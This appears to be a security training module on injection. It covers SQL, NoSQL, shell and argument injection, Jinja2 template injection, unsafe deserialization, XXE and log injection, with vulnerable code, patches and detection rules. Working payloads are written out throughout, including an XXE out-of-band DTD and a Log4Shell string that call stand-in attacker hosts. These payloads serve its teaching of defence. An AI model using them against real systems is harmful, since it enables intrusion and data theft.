# Module 07 — Injection

> Injection is what happens when a program builds *code* by gluing together *data*, and then hands the result to an interpreter: a SQL engine, a shell, a template engine, an XML parser, a deserializer, a log viewer. The interpreter cannot tell which bytes you meant as structure and which came from the user, so the user gets to write part of your program. Every bug class in this module has the same root cause and the same family of fixes: keep code and data in separate channels, so the interpreter never has to guess. You already use parameterized queries. This module shows you *why* they work at the protocol level, where the same idea is missing (shells, templates, deserializers, ORMs' escape hatches), and how attackers turn "a quote in a form field" into a database dump or a shell.

## Learning objectives
- **Explain** injection as code/data confusion, and identify the interpreter, the code channel and the data channel in any new injection class.
- **Exploit** SQL injection: authentication bypass, UNION-based extraction, boolean- and time-based blind extraction, second-order injection.
- **Explain** how parameterized queries work internally (prepare/bind in SQLite, the PostgreSQL extended query protocol, MySQL server-side prepared statements versus client-side emulation).
- **Identify** ORM pitfalls (raw fragments, `order_by` with user input, `extra()`/`literal_column`, operator injection through filter dicts).
- **Exploit** NoSQL operator injection, OS command injection, argument injection and Jinja2 SSTI → RCE.
- **Explain** why `pickle`, unsafe YAML and Java native serialization are code execution, and what a gadget chain is.
- **Exploit** XXE and describe exactly which parsers are vulnerable by default.
- **Patch** each class, and **detect** each class with logs, SAST rules and runtime signals.

## Prerequisites
- Module 06 (HTTP, URL encoding). Basic SQL. Module 03 helps for the shell and `execve` material.
- Python 3.10+. The SSTI and XXE labs create a venv and install `jinja2`, `lxml` and `defusedxml` from PyPI. Everything else is stdlib.

---

## 1. Mental model: two channels, one interpreter

```
          developer's intent                          what the interpreter receives
 ┌───────────────────────────────┐            ┌──────────────────────────────────────────┐
 │ code:  SELECT * FROM users     │            │ SELECT * FROM users WHERE name = 'x' OR   │
 │        WHERE name = ?          │  concat    │ '1'='1'                                   │
 │ data:  x' OR '1'='1            │ ─────────► │   ▲ lexer sees: string 'x', keyword OR,   │
 └───────────────────────────────┘            │     string '1', op =, string '1'          │
                                              └──────────────────────────────────────────┘
                                                 the boundary between code and data was
                                                 encoded *in-band* (the quote) and the
                                                 attacker controls in-band bytes
```

A general recipe for any injection class:

| Interpreter | Code channel | Data channel (safe) | Classic in-band delimiter |
|---|---|---|---|
| SQL engine | SQL text | bound parameters | `'`, `--`, `;` |
| Shell `/bin/sh` | command line string | `argv[]` via `execve` | `;` `|` `&` `$( )` `` ` `` newline |
| Program options | leading `-`/`--` args | args after `--` | `-` |
| Template engine | template source | render context | `{{ }}`, `{% %}` |
| HTML/JS (Module 08) | markup/script | text nodes, `textContent` | `<`, `"`, `'` |
| XML parser | DTD/entities | element text | `<!ENTITY`, `&x;` |
| Deserializer | type info + constructor calls | plain data formats (JSON) | — the whole format is code |
| LDAP / XPath | filter expression | escaped values | `*`, `(`, `)`, `'` |
| Log viewer / terminal | control chars, newlines | escaped text | `\n`, `\x1b[` |
| LLM (Module 20) | instructions | — no separate channel exists | anything |

The fix hierarchy, from strongest to weakest:
1. **Separate channels** (parameterized queries, argv lists, render context, JSON). The interpreter structurally cannot confuse the two.
2. **Allowlist validation** for the cases where data must become code: SQL identifiers, sort directions, enum values.
3. **Context-correct escaping**, when no separate channel exists. It is fragile, because you must know the interpreter's exact grammar and its version.
4. **Blocklists and WAFs**, which only buy detection signal and time. They are not fixes.

> **Interview tip:** Asked "how do you prevent SQL injection?", say "parameterized queries", then show depth. Explain that parameters travel separately from the SQL text at the protocol level, that identifiers can't be parameterized and need allowlists, and that ORMs have raw-SQL escape hatches. Mention least-privilege DB users as damage control. Ending with "and second-order injection, where stored data is later concatenated" shows experience.

---

## 2. SQL injection

### 2.1 How it works (the vulnerable pattern)
```python
query = f"SELECT id, username, role FROM users WHERE username = '{username}' AND password_hash = '{h(password)}'"
row = con.execute(query).fetchone()
```
With `username = admin'--` the SQL engine's tokenizer sees:
```
SELECT id , username , role FROM users WHERE username = 'admin' -- ' AND password_hash = '…'
                                                         └string┘ └──── comment, ignored ─────┘
```

### 2.2 Classes of SQLi and how each extracts data

```
                       ┌──────────────── can you see query output? ───────────────┐
                       │ yes (rows echoed)          │ no                           │
                       ▼                            ▼                              │
                 UNION-based              ┌── does the page differ? ──┐            │
                 (read any table          │ yes                  no   │            │
                  in one request)         ▼                      ▼    │            │
                                     boolean-blind          time-blind│            │
                                     (1 bit/request)        (SLEEP,   │            │
                 errors shown? ─► error-based               heavy query)           │
                 (data in error msg)                         out-of-band (DNS/HTTP │
                                                             via xp_dirtree,       │
                                                             UTL_HTTP, LOAD_FILE)  │
```

**Error-based** (MySQL example): `' AND extractvalue(1, concat(0x7e, (SELECT password FROM users LIMIT 1)))--`. The data comes back in the XPath error message.

**UNION-based** (Lab 07.1):
```
1) column count:   zzz%' ORDER BY 3--          → error ⇒ 2 columns
2) schema:         zzz%' UNION SELECT name, sql FROM sqlite_master WHERE type='table'--
3) data:           zzz%' UNION SELECT username||':'||role, password_hash FROM users--
```
Metadata tables per DBMS: SQLite `sqlite_master`; MySQL/PostgreSQL/MSSQL `information_schema.tables/columns`; PostgreSQL `pg_catalog`; Oracle `all_tables`.

**Boolean-blind**: make the page show something only when a condition is true, then binary-search each character:
```
Teapot%' AND (SELECT unicode(substr(password_hash,1,1)) FROM users WHERE username='admin') > 79--
```
That is ~7 requests per byte. Tools like sqlmap automate it with multithreading.

**Time-blind**: when the page never differs, use the clock: `'; SELECT CASE WHEN (cond) THEN pg_sleep(3) ELSE pg_sleep(0) END--` (PostgreSQL), `IF(cond, SLEEP(3), 0)` (MySQL), `WAITFOR DELAY '0:0:3'` (MSSQL). SQLite has no sleep; heavy expressions like `randomblob(300000000)` do the job.

**Stacked queries** (`; DROP TABLE ...`) depend on the driver. Python's `sqlite3.execute` refuses multiple statements, PHP `mysqli_multi_query` allows them, and MSSQL generally allows them. Stacked queries plus `xp_cmdshell` (MSSQL) or `COPY ... FROM PROGRAM` (PostgreSQL superuser) give OS command execution.

### 2.3 Second-order SQL injection
```
1) POST /register   username = "alice'--"        → INSERT uses parameters: stored safely ✔
2) later, admin report job:
   name = db.execute("SELECT username FROM users WHERE id=?", (uid,)).fetchone()[0]
   db.execute(f"UPDATE stats SET hits=hits+1 WHERE username = '{name}'")    ✘
```
Developers trust data "from our own database". The rule: **every** query is parameterized, whatever the data's origin.

### 2.4 How parameterization works internally

**SQLite (what `sqlite3` does):**
```
sqlite3_prepare_v2(db, "SELECT ... WHERE username = ?", ...)   → tokenize, parse, plan → VDBE bytecode
     the program now has a *slot* (register) for parameter 1
sqlite3_bind_text(stmt, 1, "admin'--", ...)                     → copies bytes into the slot
sqlite3_step(stmt)                                               → executes the fixed program
```
The attacker's bytes are never tokenized. They are a value in a register that the `Eq` opcode compares. You can see it with `EXPLAIN SELECT ... WHERE username = ?`.

**PostgreSQL extended query protocol:** the driver sends `Parse` (SQL text with `$1`), then `Bind` (parameter values as separate length-prefixed messages, text or binary), then `Execute`. The values travel in a different protocol message from the SQL.
```
F → Parse   { name:"", query:"SELECT * FROM users WHERE username = $1", types:[25] }
F → Bind    { portal:"", stmt:"", params:[ len=8, bytes "admin'--" ] }
F → Execute { portal:"", max_rows:0 }
F → Sync
```

**MySQL:** true server-side prepared statements (`COM_STMT_PREPARE` / `COM_STMT_EXECUTE`) work like PostgreSQL's. But several popular drivers (PHP PDO with `ATTR_EMULATE_PREPARES=true` by default for MySQL, older Python drivers like `PyMySQL`/`mysqlclient` with `%s`) **emulate** prepares: they escape and interpolate on the client. That is safe when the escaping matches the connection charset. Historically it broke with multibyte charsets such as GBK, where `\xbf\x27` turns `addslashes` output into a valid multibyte char followed by a bare quote. Use `utf8mb4` and set the charset at connection time.

> **Pitfall:** "Prepared statements" built with string formatting are not prepared statements: `cursor.execute("SELECT ... WHERE id = %s" % user_id)`. The `%` operator runs in Python *before* the driver sees anything. The safe form passes the tuple as a separate argument: `cursor.execute("... WHERE id = %s", (user_id,))`.

### 2.5 What you cannot parameterize
Identifiers (table and column names), keywords (`ASC`/`DESC`), `LIMIT` in some engines, and `IN (...)` lists with variable length (you generate the right number of placeholders).
```python
# Vulnerable
cur.execute(f"SELECT * FROM products ORDER BY {request.args['sort']}")
# Patched: allowlist maps user tokens to identifiers you wrote
SORTS = {"name": "name", "price": "price", "-price": "price DESC"}
cur.execute(f"SELECT * FROM products ORDER BY {SORTS.get(request.args.get('sort'), 'name')}")
# IN-list
ids = [int(x) for x in request.args.getlist("id")][:100]
cur.execute(f"SELECT * FROM t WHERE id IN ({','.join('?' * len(ids))})", ids)
```

### 2.6 ORM pitfalls
ORMs parameterize the common path, but every ORM has escape hatches:

| ORM | Vulnerable | Safe |
|---|---|---|
| SQLAlchemy | `session.execute(text(f"... {x}"))`; `.order_by(text(user))`; `literal_column(user)` | `text("... :x").bindparams(x=x)`; allowlisted column objects |
| Django | `.raw(f"...")`, `.extra(where=[f"..."])`, `RawSQL(f"...")`; `.filter(**request.GET.dict())` (field lookups such as `password__startswith` let users query fields you didn't intend) | `.raw("... %s", [x])`; explicit filter kwargs |
| ActiveRecord | `where("name = '#{params[:n]}'")`, `order(params[:sort])` | `where(name: params[:n])`, `where("name = ?", n)` |
| Sequelize | `sequelize.query(\`... ${x}\`)`; `where: req.body` passing operator objects | `replacements`/`bind`; explicit `where: {name: String(x)}` |
| Hibernate | HQL string concatenation: HQL injection | named parameters `:name` |

**Mass "filter" injection** (Django): `User.objects.filter(**request.GET.dict())` with `?password__startswith=a` makes the endpoint an oracle for every user's password hash. That isn't SQLi in the classic sense; it is the same "user controls query structure" bug at the ORM level.

### 2.7 Patched code and why it is sufficient
From `labs/sqli-login-union/patched/server.py`:
```python
row = con.execute("SELECT id, username, role, password_hash FROM users WHERE username = ?", (username,)).fetchone()
if row and hmac.compare_digest(row[3], h(password)):
    ...
rows = con.execute("SELECT name, price FROM products WHERE name LIKE ? ESCAPE '\\'", (f"%{like_escape(q)}%",)).fetchall()
```
Sufficient because the SQL text is a constant: there is no data in the code channel at all. **Not covered:** dynamic identifiers (use allowlists); stored procedures that themselves concatenate (`EXEC('SELECT ... ' + @p)`); a compromised DB account with excessive privileges (use least privilege: the web role should not be able to read `pg_shadow`, write files, or run `COPY ... PROGRAM`).

### 2.8 How to detect it in production
- **DB audit logs**: syntax errors from the app role, queries touching `information_schema`/`sqlite_master`/`pg_catalog`, `UNION` in app queries that never use it, and a sudden spike of distinct query shapes (query fingerprinting in `pg_stat_statements`).
- **App/WAF**: `'`, `--`, `/**/`, `UNION SELECT`, `SLEEP(`, `WAITFOR` in parameters. Good for alerting, useless as a control.
- **Latency anomalies** on a single endpoint with stable parameters (time-based blind).
- **SAST**: taint from request sources to `execute`/`raw`/`text` with non-constant strings (Module 12 lab).

---

## 3. NoSQL injection

### 3.1 How it works / how it breaks
MongoDB queries are *objects*. If a JSON body is passed straight into a query, the attacker can supply **operators** instead of values:
```js
// Vulnerable (Express + MongoDB)
app.post("/login", async (req, res) => {
  const user = await users.findOne({ username: req.body.username, password: req.body.password });
  if (user) return res.send("welcome " + user.username);
});
```
```http
POST /login
Content-Type: application/json

{"username": "admin", "password": {"$ne": null}}
```
`{"$ne": null}` matches any password, so this is an authentication bypass. Variants: `{"$gt": ""}`; `{"$regex": "^a"}` for blind character-by-character extraction; `$where` (server-side JS: `"$where": "sleep(5000)"`), which is code injection proper. Even with form encoding, `qs`-style parsers turn `password[$ne]=x` into `{password: {$ne: "x"}}`.

### 3.2 Patched code
```js
const username = String(req.body.username ?? "");
const password = String(req.body.password ?? "");
const user = await users.findOne({ username });
if (!user || !(await argon2.verify(user.passwordHash, password))) return res.sendStatus(401);
```
Plus: validate request schemas (e.g. `zod`/JSON Schema) so `password` must be a string; disable server-side JS (`--noscripting` / `security.javascriptEnabled: false`); use `mongo-sanitize` or Mongoose's `sanitizeFilter` as defense in depth.

**Why it works:** coercing to a primitive removes the attacker's ability to send an object, which is the whole structure channel. Checking the password in application code (against a hash) means there's no query logic to subvert.

**Detection:** request bodies with keys starting with `$` or containing `[$`; MongoDB profiler entries with `$where`/`$regex` on auth collections.

---

## 4. OS command injection and argument injection

### 4.1 How it works
```python
subprocess.run(f"ping -c 1 -W 1 {host}", shell=True)     # Python
os.system("convert " + filename + " out.png")              # Python
exec("git log " + branch)                                  # Node child_process.exec
Runtime.getRuntime().exec("sh -c 'ping " + host + "'")     # Java
```
`shell=True` means `execve("/bin/sh", ["sh", "-c", "<string>"])`. The shell's grammar applies to your string:

| Metachar | Effect | Example payload |
|---|---|---|
| `;` / newline | sequence | `127.0.0.1; id` · `127.0.0.1%0aid` |
| `&&` / `\|\|` | conditional | `x \|\| id` |
| `\|` | pipe | `127.0.0.1 \| id` |
| `$( )` / `` ` ` `` | substitution (runs even inside an argument) | `$(id)` |
| `>` `<` | redirection | `x > /var/www/shell.php` |
| `$IFS`, `{a,b}` | evade space filters | `cat${IFS}/etc/passwd` · `{cat,/etc/passwd}` |
| `*` `?` | globbing | `/???/??t /etc/passwd` |

### 4.2 Exploit (Lab 07.2)
```
GET /ping?host=127.0.0.1%3B%20id     → uid=0(root) gid=0(root) groups=0(root)
```

### 4.3 Patched code
```python
if not valid_target(host):                                  # ipaddress.ip_address() or strict hostname regex
    return 400
argv = [shutil.which("ping"), "-c", "1", "-W", "1", "--", host]
subprocess.run(argv, shell=False, capture_output=True, timeout=10)
```
**Why it works:** with a list and `shell=False`, Python calls `execve(path, argv, env)`. `host` arrives in ping's `argv[6]` as one C string and no shell parses it.

### 4.4 Argument injection: when no shell is not enough
Even without a shell, if the value starts with `-` the *program* parses it as an option:

| Program | Injected argument | Effect |
|---|---|---|
| `curl` | `-o /var/www/x.php` / `-K /attacker/config` | write files, load config |
| `git` | `--upload-pack='touch /tmp/pwn'` (`git ls-remote`, `clone`) | command execution |
| `tar` | `--checkpoint=1 --checkpoint-action=exec=sh x.sh` | command execution (classic wildcard trick with `tar *`) |
| `ssh` | `-oProxyCommand=sh -c ...` | command execution |
| `find` | `-exec sh -c ... ;` | command execution |
| `zip` | `-TT 'sh -c ...' -T` | command execution |
| `sendmail` | `-X/var/www/log.php` | write file (PHPMailer CVE-2016-10033) |
| `ping` | `-f`, `-s 65000` | flood (DoS) |

**Defenses:** put `--` before user values (POSIX end-of-options), validate that values don't start with `-`, allowlist values, and prefer libraries over CLIs. For git, prefix refs with `refs/heads/` and use `--end-of-options` (git ≥ 2.24).

### 4.5 How to detect it in production
Process-lineage rules: `web server → sh/bash/cmd.exe/powershell` and especially → `id`, `whoami`, `uname`, `curl`, `wget`, `nc`, `bash -i`. Seccomp or AppArmor profiles that forbid `execve` for web workers turn command injection into a crash plus an alert.

---

## 5. Server-side template injection (SSTI)

### 5.1 How it works
Template engines compile template *source* into code: Jinja2 compiles to Python bytecode, Twig to PHP, Freemarker/Velocity into Java object graphs. SSTI happens when user input becomes part of the template **source**:
```python
# Vulnerable
env.from_string("<h1>Hello " + name + "!</h1>").render()
render_template_string(f"Hello {request.args['name']}")     # Flask
```
versus data in the context (safe):
```python
env.from_string("<h1>Hello {{ name }}!</h1>").render(name=name)
```

### 5.2 Detection and fingerprinting
```
 {{7*7}} → 49 ? ──yes──► {{7*'7'}} → 7777777 ? ──yes──► Jinja2
     │                          └─────── 49 ─────────► Twig
     no
     ▼
 ${7*7} → 49 ? ──yes──► Freemarker / Velocity / Thymeleaf(SpEL) / Mako
 <%= 7*7 %> → 49 ? ─────► ERB (Ruby) / EJS (Node)
 #{7*7} → 49 ? ─────────► Pug / Ruby string interpolation
```

### 5.3 The Jinja2 → RCE chain explained
Jinja2 expressions are Python attribute and item lookups. The goal is to get from any object the template can reach to a module that imported `os`:
```
cycler                         a Jinja2 global (class jinja2.utils.Cycler)
  .__init__                    plain Python function defined in jinja2/utils.py
    .__globals__               that module's global dict … which contains 'os'
      .os.popen('id').read()   run a shell command, read its output
```
A generic chain that does not depend on any specific global:
```
''.__class__                → <class 'str'>
  .__mro__[1]               → <class 'object'>
    .__subclasses__()       → every class loaded in the interpreter
      [i]                   → e.g. warnings.catch_warnings
        .__init__.__globals__['__builtins__']['__import__']('os').popen('id').read()
```
In Flask, `config` (secrets!), `request`, `url_for.__globals__` and `get_flashed_messages.__globals__` are common starting points.

### 5.4 Patched code and the sandbox question
```python
env = SandboxedEnvironment(autoescape=True)
GREETING = env.from_string("<h1>Hello {{ name }}!</h1>")
GREETING.render(name=name)
```
The constant template is the fix. `SandboxedEnvironment` blocks `_`-prefixed attributes and known-unsafe callables (Lab 07.3 verifies all three payloads raise `SecurityError`), but Jinja2's sandbox has a history of escapes (CVE-2016-10745, CVE-2019-10906, CVE-2024-56326, CVE-2025-27516). If users must author templates, use a logic-less language and render in an isolated, secret-free worker.

**Detection:** `{{`/`{%`/`${` plus `__class__`, `__globals__`, `__subclasses__`, `popen`, `getRuntime` in inputs; template rendering errors; worker processes spawning shells.

---

## 6. Insecure deserialization

### 6.1 How it works: deserializers that construct arbitrary objects
Some serialization formats encode *types and how to construct them*. The deserializer then instantiates classes and calls methods chosen by the input.

**Python pickle** is a stack-machine program:
```
\x80\x02                     PROTO 2
c__builtin__\neval\n         GLOBAL  → push builtins.eval   (any importable callable!)
X...."__import__('os')..."   BINUNICODE → push the argument string
\x85                         TUPLE1
R                            REDUCE  → call eval(arg)   ← code execution
.                            STOP
```
An object controls this via `__reduce__`:
```python
class Evil:
    def __reduce__(self):
        return (os.system, ("id",))
pickle.loads(pickle.dumps(Evil()))   # runs `id`
```
The Python docs say plainly: *"Warning: The pickle module is not secure. Only unpickle data you trust."* The same holds for `marshal`, `shelve`, `joblib`, `dill`, `numpy.load(allow_pickle=True)`, `pandas.read_pickle`, and `torch.load` without `weights_only=True` (this is Module 23's model supply-chain risk).

**PyYAML:** `yaml.load(data, Loader=yaml.UnsafeLoader)` (and `yaml.load` without a Loader before PyYAML 5.1) supports tags such as `!!python/object/apply:os.system ["id"]`. Use `yaml.safe_load`.

**Java native serialization:** `ObjectInputStream.readObject()` instantiates any `Serializable` class on the classpath and invokes its `readObject`/`readResolve`, plus whatever those call (`hashCode`, `compareTo`, `toString`, `invoke`...).

### 6.2 Gadget chains, conceptually
You can't send new code to a Java deserializer, but you can arrange *existing* classes (gadgets) so that their deserialization callbacks call each other and eventually something dangerous. This is return-oriented programming at the object level.

```
ObjectInputStream.readObject()
  └─ HashMap.readObject()            re-hashes keys → calls key.hashCode()
       └─ TiedMapEntry.hashCode()     → calls map.get(key)
            └─ LazyMap.get()           missing key → calls factory.transform(key)
                 └─ ChainedTransformer.transform()
                      ├─ ConstantTransformer → Runtime.class
                      ├─ InvokerTransformer  → .getMethod("getRuntime")
                      ├─ InvokerTransformer  → .invoke(null)       → Runtime object
                      └─ InvokerTransformer  → .exec("calc")       ← code execution
   (shape of the Apache Commons Collections chain; ysoserial "CommonsCollections5/6")
```
Key insights:
- The vulnerability is the **deserialization of untrusted data**. The gadget library (Commons Collections, Spring, Groovy...) only supplies the parts. Removing one gadget library doesn't fix the class of bug.
- The same pattern exists in .NET (`BinaryFormatter`, now removed in .NET 9; Json.NET with `TypeNameHandling.All`), PHP (`unserialize` plus `__wakeup`/`__destruct` POP chains, and `phar://` metadata), Ruby (`Marshal.load`, `YAML.load`), and Node (`node-serialize` with IIFE functions).
- Jackson/fastjson "polymorphic typing" (`@class` in JSON) turns JSON into a gadget-capable format. JSON is only safe when the *library* does not instantiate arbitrary types.

### 6.3 Patched code (Lab 07.4)
```python
def sign(obj):
    raw = json.dumps(obj, separators=(",", ":"), sort_keys=True).encode()
    return b64e(raw) + "." + b64e(hmac.new(KEY, raw, hashlib.sha256).digest())

def verify(token):
    data_b64, sig_b64 = token.split(".", 1)
    raw = b64d(data_b64)
    if not hmac.compare_digest(b64d(sig_b64), hmac.new(KEY, raw, hashlib.sha256).digest()):
        return None                     # reject before parsing
    obj = json.loads(raw)               # data-only format
    return {k: v for k, v in obj.items() if k in ALLOWED and v in ALLOWED[k]}
```
**Why it works:** JSON can only build primitives, lists and dicts, so the parse can't call code. The MAC means only server-issued blobs get parsed. **Not covered:** JSON libraries with polymorphic typing; signing a dangerous format (a leaked key turns back into RCE); the business-logic meaning of the values (validate the schema).

In Java: avoid `ObjectInputStream` on untrusted data. If you must use it, set a JEP 290 `ObjectInputFilter` allowlist (`jdk.serialFilter`), and prefer JSON/protobuf with no polymorphic typing.

### 6.4 Detection
Magic bytes in inputs: Java `AC ED 00 05` (base64 `rO0AB`), .NET BinaryFormatter `00 01 00 00 00 FF FF FF FF`, Python pickle `\x80\x02`..`\x80\x05`, PHP `O:8:"stdClass"`. Plus the JVM or worker spawning processes, and DNS lookups from app servers (ysoserial's `URLDNS` gadget is the standard blind probe).

---

## 7. XML external entities (XXE)

### 7.1 How it works
XML 1.0 includes a macro system, the DTD. An entity declared `SYSTEM "uri"` gets its replacement text from that URI:
```xml
<?xml version="1.0"?>
<!DOCTYPE order [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">        <!-- external general entity -->
]>
<order><item>&xxe;</item></order>                   <!-- expanded during parsing -->
```
Attacks:
- **File disclosure** (in-band): the entity's content is reflected in the response.
- **SSRF**: `SYSTEM "http://169.254.169.254/latest/meta-data/"` (Module 10).
- **Blind / out-of-band**: parameter entities plus an attacker-hosted DTD:
  ```xml
  <!DOCTYPE x [ <!ENTITY % ext SYSTEM "http://attacker/evil.dtd"> %ext; ]>
  <!-- evil.dtd -->
  <!ENTITY % file SYSTEM "file:///etc/hostname">
  <!ENTITY % wrap "<!ENTITY &#x25; send SYSTEM 'http://attacker/?d=%file;'>">
  %wrap; %send;
  ```
- **Error-based**: point a SYSTEM id at `file:///nonexistent/%file;` and read the data from the parser error.
- **Billion laughs** (entity expansion DoS): 10 levels of 10× references expand to 10⁹ copies.
- **XInclude**: `<xi:include parse="text" href="file:///etc/passwd"/>` when you can't control the DOCTYPE.

### 7.2 Which parsers are vulnerable by default?
Being precise here matters, because it is a common interview trap:
- **Python stdlib** (`xml.etree`, `minidom`, `sax` since 3.7.1): does **not** resolve external entities. Expat ≥ 2.4.1 adds billion-laughs protection. The Python docs' "XML vulnerabilities" table is the reference.
- **lxml ≥ 5.0**: external entities **not** resolved by default (`resolve_entities='internal'`). Before 5.0 they were. Many codebases pin old lxml.
- **Java JAXP** (`DocumentBuilderFactory`, `SAXParserFactory`, `XMLInputFactory`, `TransformerFactory`, `SchemaFactory`): historically **vulnerable by default**. You must set `disallow-doctype-decl` or the equivalents. This is the most common modern XXE source.
- **.NET**: `XmlDocument` before .NET Framework 4.5.2 was vulnerable by default; newer defaults are safe.
- **PHP**: libxml2 ≥ 2.9 disables external entity loading by default; `LIBXML_NOENT` re-enables substitution.

### 7.3 Vulnerable / patched (Lab 07.5)
```python
# Vulnerable: explicitly enabling DTD loading and entity resolution
PARSER = etree.XMLParser(load_dtd=True, resolve_entities=True, no_network=False)
root = etree.fromstring(data, PARSER)

# Patched
import defusedxml.ElementTree as SafeET
root = SafeET.fromstring(data, forbid_dtd=True)          # raises DTDForbidden
# or, staying on lxml:
etree.XMLParser(resolve_entities=False, load_dtd=False, no_network=True)  # and reject DOCTYPE
```
```java
// Java: the single most effective setting
DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
dbf.setFeature("http://apache.org/xml/features/disallow-doctype-decl", true);
dbf.setXIncludeAware(false);
dbf.setExpandEntityReferences(false);
```
**Why it works:** without a DTD there are no entities to expand. **Not covered:** XSLT injection (stylesheets are code), XML signature wrapping in SAML (Module 09), and parsers inside other tools (office converters, SVG rasterizers).

**Detection:** `<!DOCTYPE` with `<!ENTITY ... SYSTEM` in request bodies; egress from app servers to unexpected hosts; `file://` reads by the app user (auditd).

---

## 8. Log injection (and its big sibling, Log4Shell)

### 8.1 How it works / breaks
Logs are a data channel that other interpreters later read: humans in a terminal, log parsers, SIEM pipelines, HTML log viewers.
```python
log.info(f"login failed for user {username}")
# username = "bob\n2026-12-20 10:00:01 INFO login succeeded for user admin"
```
- **CRLF/newline injection** forges log entries and hides an attack, or breaks parsers (CWE-117).
- **ANSI escape injection** (`\x1b[2J`, `\x1b]8;;http://evil\a`): rewrites or hides terminal output for the admin running `tail -f`.
- **Stored XSS in log viewers**: `<script>` in a User-Agent rendered by a web dashboard.
- **Log4Shell (CVE-2021-44228)**: Log4j 2 evaluated `${...}` *lookups inside logged messages*. `${jndi:ldap://attacker/a}` in any logged string (User-Agent, username) made the JVM fetch and load a remote class. The logger itself was the interpreter: injection at internet scale.

### 8.2 Patched code
```python
import json, logging
class JsonFormatter(logging.Formatter):
    def format(self, record):
        return json.dumps({"ts": self.formatTime(record), "level": record.levelname,
                           "msg": record.getMessage(), **getattr(record, "fields", {})})
log.info("login failed", extra={"fields": {"username": username}})   # data stays a JSON string value
```
Structured logging (JSON) escapes newlines and control characters by construction: the value is data in a field, not part of the line format. For Log4j: upgrade (≥ 2.17.1), and `formatMsgNoLookups` was only a stopgap for old versions. Viewers must HTML-encode.

**Detection:** log lines that fail schema parsing, control characters in fields, `${jndi:` / `${env:` / `${lower:` patterns (with their many obfuscations) in any header.

---

## 8a. SQLi field reference: the same attack across engines

When you find an injection point, you first fingerprint the DBMS, then use its dialect. Keep this table handy.

| Goal | MySQL / MariaDB | PostgreSQL | MSSQL | Oracle | SQLite |
|---|---|---|---|---|---|
| Comment | `-- ` (needs space), `#`, `/* */` | `--`, `/* */` | `--`, `/* */` | `--` | `--`, `/* */` |
| Concatenate | `CONCAT(a,b)` | `a \|\| b` | `a + b` | `a \|\| b` | `a \|\| b` |
| Version | `@@version` | `version()` | `@@version` | `SELECT banner FROM v$version` | `sqlite_version()` |
| Current user | `current_user()` | `current_user` | `SYSTEM_USER` | `USER` | n/a |
| List tables | `information_schema.tables` | `information_schema.tables` / `pg_tables` | `information_schema.tables` | `all_tables` | `sqlite_master` |
| Substring | `SUBSTRING(s,i,1)` | `SUBSTRING(s,i,1)` | `SUBSTRING(s,i,1)` | `SUBSTR(s,i,1)` | `substr(s,i,1)` |
| Sleep | `SLEEP(3)` | `pg_sleep(3)` | `WAITFOR DELAY '0:0:3'` | `dbms_pipe.receive_message(('a'),3)` | heavy `randomblob()` |
| Conditional | `IF(c,a,b)` | `CASE WHEN c THEN a ELSE b END` | `IIF(c,a,b)` / `CASE` | `CASE` | `CASE` / `iif()` |
| Stacked queries | driver-dependent | usually yes | yes | no | driver-dependent |
| OS interaction | `INTO OUTFILE`, `LOAD_FILE()` (FILE priv) | `COPY ... TO/FROM PROGRAM` (superuser), `lo_import` | `xp_cmdshell`, `xp_dirtree` (OOB SMB/DNS) | `UTL_HTTP`, `DBMS_JAVA` | `ATTACH DATABASE` to write a file |
| Error-based | `extractvalue(1,concat(0x7e,(...)))` | `CAST((...) AS int)` error | `CONVERT(int,(...))` | `CTXSYS.DRITHSX.SN` | limited |

**Fingerprinting trick:** pick expressions that only one engine accepts. `' AND 'a'||'b'='ab` is true in PostgreSQL, Oracle and SQLite. In MySQL, `||` means OR (unless `PIPES_AS_CONCAT` is set), so the result differs. `' AND @@version LIKE '%'--` errors outside MySQL/MSSQL.

### The injection context matters as much as the dialect
```
WHERE id = <INPUT>                 numeric: no quote needed →  1 OR 1=1
WHERE name = '<INPUT>'             string:  close it        →  x' OR '1'='1
WHERE name LIKE '%<INPUT>%'        LIKE:    close quote AND keep syntax valid → zzz%' UNION ...--
ORDER BY <INPUT>                   identifier: no UNION allowed; use CASE for blind →
                                     (CASE WHEN (cond) THEN name ELSE price END)
INSERT ... VALUES ('<INPUT>', 0)   insert:  x', 1)-- (change other columns, e.g. is_admin)
LIMIT <INPUT>                      MySQL < 8: PROCEDURE ANALYSE tricks; mostly blind
JSON operators (->>, @>)           PostgreSQL JSON paths built from input
```

### Real-world case studies
| Incident | Class | Lesson |
|---|---|---|
| Heartland Payment Systems (2008) | SQLi as initial access → malware on payment network; ~130M cards | One injection in a peripheral web app reached the crown jewels because of flat networks |
| TalkTalk (2015) | SQLi in legacy pages inherited through an acquisition; ~157k customers | Attack surface includes forgotten legacy apps; regulators fined the company £400k |
| Equifax (2017) | Expression-language injection (Apache Struts OGNL via `Content-Type`, CVE-2017-5638) | Injection in a framework you depend on: patch management *is* injection defense |
| Log4Shell (2021) | Logger lookup injection, CVE-2021-44228 | Passive-looking sinks can be interpreters; SBOMs mattered for finding every copy |
| MOVEit Transfer (2023) | SQLi (CVE-2023-34362) mass-exploited by the Cl0p group to steal data from thousands of organisations | A single SQLi in a widely deployed appliance becomes a supply-chain-scale breach |

> **In production:** Pair every injection fix with a *regression test* that sends the exploit payload and asserts the safe behaviour, like the labs' `test.sh`. Injection bugs come back when code is refactored, and a test pins the fix.


---

## 9. Other injection targets you will meet
| Target | Vulnerable | Payload | Fix |
|---|---|---|---|
| LDAP | `(&(uid=` + u + `)(userPassword=` + p + `))` | `u = *)(uid=*))(|(uid=*` | RFC 4515 escaping (`\2a` for `*`), library filter builders |
| XPath | `//user[name='` + u + `' and pass='` + p + `']` | `' or '1'='1` | Parameterized XPath (`XPathVariableResolver`) or escaping |
| Email headers (SMTP) | `To: ` + addr | `a@x.com\r\nBcc: victims...` | Reject CR/LF; use the mail library's address API |
| HTTP response headers | `Location: ` + url | `%0d%0aSet-Cookie:...` (response splitting) | Modern frameworks reject CR/LF in header values; don't bypass them |
| CSV / spreadsheet formulas | export user data to CSV | `=HYPERLINK("http://evil/?"&A1)`, `=cmd|' /C calc'!A0` | Prefix cells starting with `= + - @ \t \r` with `'` |
| Regex | `re.compile(user)` | `(a+)+$` → ReDoS (Module 10) | `re.escape()` for literals; timeouts / RE2 |
| Expression languages (SpEL, OGNL, MVEL) | `parser.parseExpression(user)` | `T(java.lang.Runtime).getRuntime().exec('id')` | Never evaluate user input as an expression (Equifax: Struts OGNL, CVE-2017-5638) |
| GraphQL / JSON paths | string-built queries | (Module 11) | variables |
